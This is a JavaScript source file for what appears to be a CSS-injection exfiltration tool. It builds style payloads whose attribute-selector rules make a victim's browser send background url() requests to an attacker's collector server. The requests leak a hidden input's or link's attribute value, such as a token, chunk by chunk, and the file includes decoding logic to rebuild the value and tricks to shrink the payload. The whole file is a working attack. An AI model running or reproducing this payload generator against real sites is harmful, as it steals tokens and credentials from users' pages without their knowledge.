// CSS payload generator. Loaded by public/index.html in the browser and
// required by the tests in Node so both exercise the same code.
//
// Every rule tests the attribute for some text and sets a custom property to a
// url(). A single `background` lists the properties, so each matching rule
// becomes one request:
//
//   GET /abc     the attribute contains "abc" (non-hex: "aB", case-sensitive)
//   GET /g/2x    ...at least one of the longer windows in group 2x
//   GET /s/0a    the token's first char is "a"; /s/1b its second
//   GET /e/0a    the token's last char but one is "a"; /e/1b its last
//
// Short windows are leaked one by one. Longer ones say much more about the
// order of the token, but there are tens of thousands of them, and a rule with
// its own property and URL costs ~50 bytes against ~14 for one attribute test.
// So they are spread over groups that share a rule. A long window can only be
// there if the shorter windows inside it are, which leaves so few possible ones
// that a group's request nearly always points at a single window. See
// probePlan() for the sizes and candidateWindows() for the decoding.
//
// Non-hex charsets (alphanumeric, base64, base64url) leak every 2-char window
// with its case. Their 3-char windows are either matched case-insensitively,
// which takes the fewest bytes, or exactly (`exact`), which takes about 2.5
// times as many and leaves far fewer tokens ambiguous.
//
// A "/" in a leaked chunk is sent as %2F so it stays one path segment.
(function (root) {
  const HEX = '0123456789abcdef';
  const DIGITS = '0123456789';
  const LOWER = 'abcdefghijklmnopqrstuvwxyz';
  const UPPER = LOWER.toUpperCase();
  // fold: the case-insensitive alphabet the windows are built from. cased:
  // letters can be either case (so case pairs are probed). windows: the
  // window sizes offered, default first.
  const CHARSETS = {
    hex: { fold: HEX, cased: false, windows: [4, 3] },
    alnum: { fold: DIGITS + LOWER, cased: true, windows: [3] },
    base64: { fold: DIGITS + LOWER + '+/=', cased: true, windows: [3] },
    base64url: { fold: DIGITS + LOWER + '-_', cased: true, windows: [3] },
  };
  const ANCHOR_LENGTH = 2;
  const MAX_LAYERS_PER_BOX = 25000;
  // How many requests the long windows are spread over. More groups means fewer
  // windows sharing one, so fewer that can't be told apart, for ~50 bytes each.
  const HEX_GROUPS = 4096;
  const CASED_GROUPS = 8192;
  const PSEUDO_BOXES = ['::before', '::after'];
  const NAME_CHARS = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_';

  function shortName(index) {
    // The leading -- makes digits valid too; custom properties are case-sensitive.
    let name = '';
    do {
      name = NAME_CHARS[index % NAME_CHARS.length] + name;
      index = Math.floor(index / NAME_CHARS.length) - 1;
    } while (index >= 0);
    return name;
  }

  function attributeValue(value) {
    if (/^(?:--|-?[A-Za-z_])[A-Za-z0-9_-]*$/.test(value)) return value;
    const quoted = '"' + value.replace(/["\\\n\r\f\0]/g, c => {
      if (c === '\0') return '\ufffd';
      return /[\n\r\f]/.test(c) ? '\\' + c.charCodeAt(0).toString(16) + ' ' : '\\' + c;
    }) + '"';
    // An escaped punctuation mark costs one byte, versus two quote marks.
    // Keep numeric starts and control characters quoted; their identifier
    // escapes are longer and can consume following hex digits.
    if (!value || /^(?:[0-9]|-[0-9])/.test(value) || /[^\x21-\x7e]/.test(value)) return quoted;
    const ident = value.replace(/[^A-Za-z0-9_-]/g, '\\$&');
    return ident.length < quoted.length ? (ident === '-' ? '\\-' : ident) : quoted;
  }

  // The shortest spelling of an IPv4 address. The last part may cover several
  // bytes: 10.0.0.5 is also 10.5, and 192.168.1.10 is 3232235786.
  function shortIPv4(host) {
    const [a, b, c, d] = new URL(`http://${host}`).hostname.split('.').map(Number);
    const low = c * 256 + d;
    return [`${a}.${b}.${c}.${d}`, `${a}.${b}.${low}`, `${a}.${b * 65536 + low}`,
      `${a * 16777216 + b * 65536 + low}`].reduce((best, s) => (s.length < best.length ? s : best));
  }

  function collectorURL(server) {
    // Keep the abbreviation literal: URL serialization expands it again.
    // Keep localhost: it can resolve to IPv6 and is a different origin for
    // CSP. HTTPS names must remain intact for certificate validation too.
    return server.replace(/^(http:\/\/)(\d{1,3}(?:\.\d+){1,3})(?=[:/]|$)/i, (_, scheme, host) => scheme + shortIPv4(host));
  }

  // The collector without its scheme, which the page's own then replaces. Only
  // for pages served over the same scheme as the collector.
  const schemeRelative = server => collectorURL(server).replace(/^https?:/i, '');

  function backgroundList(props) {
    // Matching values carry their own commas. Missing props contribute no layer.
    return props.map(p => `var(--${p},)`).join('') + 'none';
  }

  function allWindows(alphabet, length) {
    const chars = [...alphabet];
    let out = [''];
    for (let i = 0; i < length; i++) {
      const next = [];
      for (const prefix of out) for (const c of chars) next.push(prefix + c);
      out = next;
    }
    return out;
  }

  const charsetOf = name => CHARSETS[Object.hasOwn(CHARSETS, name || '') ? name : 'hex'];
  const charsetName = name => (Object.hasOwn(CHARSETS, name || '') ? name : 'hex');
  const windowSizeFor = (charset, size) => {
    const { windows } = charsetOf(charset);
    return windows.includes(Number(size)) ? Number(size) : windows[0];
  };
  // Every char a token in this charset can contain.
  const alphabetOf = cs => (cs.cased ? cs.fold + UPPER : cs.fold);
  const isLetter = c => (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z');

  const foldFor = cs => (cs.cased ? str => str.toLowerCase() : str => str);

  // The windows of `str` made only of the alphabet's chars.
  function windowsIn(str, alphabet, k) {
    const out = new Set();
    for (let i = 0; i + k <= str.length; i++) {
      const w = str.slice(i, i + k);
      if ([...w].every(c => alphabet.includes(c))) out.add(w);
    }
    return out;
  }

  // One-shot mode's alphabet: the union of the non-hex ones, so that one set of
  // probes covers a value in any charset.
  const AUTO = { fold: DIGITS + LOWER + '+/=-_', cased: true };

  // What a payload leaks about a value.
  //   base:   the short windows, one request each
  //   levels: the longer windows, `groups` requests between them. Each level is
  //           one char longer than the one before. `ci` ones are lowercased.
  function probePlan({ charset, windowSize, exact } = {}) {
    const auto = charset === 'auto';
    const cs = auto ? AUTO : charsetOf(charset);
    const alphabet = alphabetOf(cs);
    const hexLevel = offset => ({ k: 4, alphabet: HEX, ci: false, groups: HEX_GROUPS, offset });
    if (!cs.cased) {
      return { cs, base: { k: 3, alphabet }, levels: windowSizeFor(charset, windowSize) === 4 ? [hexLevel(0)] : [] };
    }
    const levels = [{ k: 3, alphabet: exact ? alphabet : cs.fold, ci: !exact, groups: CASED_GROUPS, offset: 0 }];
    // 3-char windows leave long hex values ambiguous.
    if (auto) levels.push(hexLevel(CASED_GROUPS));
    return { cs, base: { k: 2, alphabet }, levels };
  }

  // The group a window is in: a hash, so that windows likely to occur together
  // don't share one more often than chance.
  function groupOf(w, { alphabet, groups, offset }) {
    let x = 0;
    for (const c of w) x = x * alphabet.length + alphabet.indexOf(c);
    x = Math.imul(x + 1, 0x9e3779b1) >>> 0;
    x = Math.imul(x ^ (x >>> 15), 0x85ebca6b) >>> 0;
    return offset + (x >>> 8) % groups;
  }

  // Every window probe in a plan: { tests: [[op, value, ci]], path }.
  function windowProbes(plan) {
    const probes = allWindows(plan.base.alphabet, plan.base.k)
      .map(w => ({ tests: [['*=', w, false]], path: pathChunk(w) }));
    for (const level of plan.levels) {
      const groups = new Map();
      for (const w of allWindows(level.alphabet, level.k)) {
        const id = groupOf(w, level);
        if (!groups.has(id)) groups.set(id, []);
        groups.get(id).push(['*=', w, level.ci]);
      }
      for (const [id, tests] of groups) probes.push({ tests, path: `g/${id.toString(36)}` });
    }
    return probes;
  }

  // Probes for the first (`s`) or last (`e`) ANCHOR_LENGTH chars of a token, one
  // position at a time: a value only has one of each, so the chars can't be
  // paired up wrongly, and it takes far fewer rules than a rule per pair.
  // `tests(chars)` gives the tests for those chars at that end.
  function anchorProbes(cs, side, tests) {
    const probes = [];
    for (let i = 0; i < ANCHOR_LENGTH; i++) {
      for (const c of cs.fold) {
        // The char at the very edge of the value needs no neighbour.
        const edge = side === 's' ? i === 0 : i === ANCHOR_LENGTH - 1;
        const chars = edge ? [c] : [...cs.fold].map(o => (side === 's' ? o + c : c + o));
        probes.push({ tests: chars.flatMap(tests), at: `${side}${i}`, path: `${side}/${i}${pathChunk(c)}` });
      }
    }
    return probes;
  }

  // The longest windows that can be in the value, given the `base` windows and
  // `groups` that leaked: every shorter window in them leaked, and so did their
  // group. `units` maps each to what its presence would explain: its group, or
  // the window itself where windows are leaked one by one. `cs` is the value's
  // own charset, which is narrower than the plan's for an `auto` payload.
  function candidateWindows(plan, base, groups, cs = plan.cs) {
    const own = alphabetOf(cs);
    const inCharset = w => [...w].every(c => own.includes(c));
    let windows = [...base].filter(inCharset);
    let units = new Map(windows.map(w => [w, w]));
    const hit = new Set(groups);
    for (const level of plan.levels) {
      // A level over fewer chars than the charset has can't extend all of it.
      if (![...cs.fold].every(c => level.alphabet.includes(c))) break;
      const next = new Map();
      for (const w of windows) {
        const from = w.slice(0, -1);
        if (!next.has(from)) next.set(from, []);
        next.get(from).push(w.slice(-1));
      }
      units = new Map();
      for (const w of windows) {
        for (const c of next.get(w.slice(1)) || []) {
          const longer = level.ci ? (w + c).toLowerCase() : w + c;
          const id = groupOf(longer, level);
          if (hit.has(id)) units.set(longer, id);
        }
      }
      windows = [...units.keys()];
    }
    return { windows, units };
  }

  // A leaked chunk as a URL path segment.
  const pathChunk = c => c.replace(/\//g, '%2F');

  // One attribute test, optionally ASCII case-insensitive.
  function attributeTest(attr, op, value, ci) {
    const v = attributeValue(value);
    // ASCII case folding cannot change a value containing no letters.
    ci = ci && /[a-z]/i.test(value);
    return `[${attr}${op}${v}${ci ? (v.startsWith('"') ? 'i' : ' i') : ''}]`;
  }

  const anyOf = tests => (tests.length > 1 ? `:is(${tests.join(',')})` : tests[0]);

  function generateCSS(cfg, server) {
    server = collectorURL(server);
    const { selector, attribute, tag, startContext, endContext, useStartsWith, useEndsWith } = cfg;
    const plan = probePlan(cfg);
    const ci = plan.cs.cased;
    // A hidden input can't render its own background, so its requests need
    // another element. Two ways to reach one:
    //   :has() (default): the root, via `html:has(&[...])`. Immune to a hidden
    //     sibling, at the cost of a `html:has()` test per rule.
    //   sibling: the next sibling, via `&[...]+*`. Cheaper, but breaks if the
    //     input is followed by another non-rendering element.
    // Anchors render themselves, so hostMode is ignored for them.
    const useHas = tag === 'input' && cfg.hostMode === 'has';
    // For hidden inputs in sibling mode the requests are made by the next sibling.
    const target = !useHas && tag === 'input' ? '+*' : '';
    const rules = [];
    const layers = [];
    const rule = ({ tests, path }, prop) => {
      const match = anyOf(tests.map(([op, value, caseless]) => attributeTest(attribute, op, value, caseless)));
      const subject = useHas ? `html:has(&${match})` : `&${match}${target}`;
      rules.push(`${subject}{--${prop}:url(${server}/${path}),}`);
    };

    // Start/end props contain a hyphen, so they can never clash with a
    // shortName() (alphanumeric/underscore) used for the window props.
    const anchors = [
      ...anchorProbes(plan.cs, 's', c => [useStartsWith ? ['^=', c, ci] : ['*=', startContext + c, ci]]),
      ...anchorProbes(plan.cs, 'e', c => [useEndsWith ? ['$=', c, ci] : ['*=', c + endContext, ci]]),
    ];
    for (const probe of anchors) rule(probe, `${probe.at}-`);
    windowProbes(plan).forEach((probe, i) => {
      layers.push(shortName(i));
      rule(probe, layers[i]);
    });

    // Keep the existing per-box limits even though unmatched probes now vanish.
    // Custom properties are inherited by the pseudo-elements.
    const all = [...new Set(anchors.map(a => `${a.at}-`)), ...layers];
    const boxCount = Math.ceil(all.length / MAX_LAYERS_PER_BOX);
    const perBox = Math.ceil(all.length / boxCount);
    // In :has() mode the root hosts the layers (html:has(&) is <html> whenever
    // the input exists); otherwise the next sibling (input) or the element
    // itself (anchor) does.
    const host = useHas ? 'html:has(&)' : (tag === 'input' ? '&+*' : '&');
    let body = '';
    for (let i = 0; i < boxCount; i++) {
      const background = `background:${backgroundList(all.slice(i * perBox, (i + 1) * perBox))}`;
      if (i === 0) {
        if (useHas) body += `${host}{${background}}`;
        else body += tag === 'input' ? `${host}{display:inline-block;${background}}` : background + ';';
      } else body += `${host}${PSEUDO_BOXES[i - 1]}{content:"";display:inline-block;${background}}`;
    }
    return `<style>${selector}{${rules.join('')}${body}}</style>`;
  }

  const api = {
    HEX, CHARSETS, ANCHOR_LENGTH, MAX_LAYERS_PER_BOX, PSEUDO_BOXES,
    shortName, attributeValue, attributeTest, collectorURL, schemeRelative, backgroundList, allWindows,
    charsetOf, charsetName, windowSizeFor, alphabetOf, isLetter, foldFor, windowsIn, pathChunk, anyOf,
    probePlan, groupOf, windowProbes, anchorProbes, candidateWindows, generateCSS,
  };
  if (typeof module !== 'undefined' && module.exports) module.exports = api;
  else Object.assign(root, api);
})(typeof window !== 'undefined' ? window : globalThis);
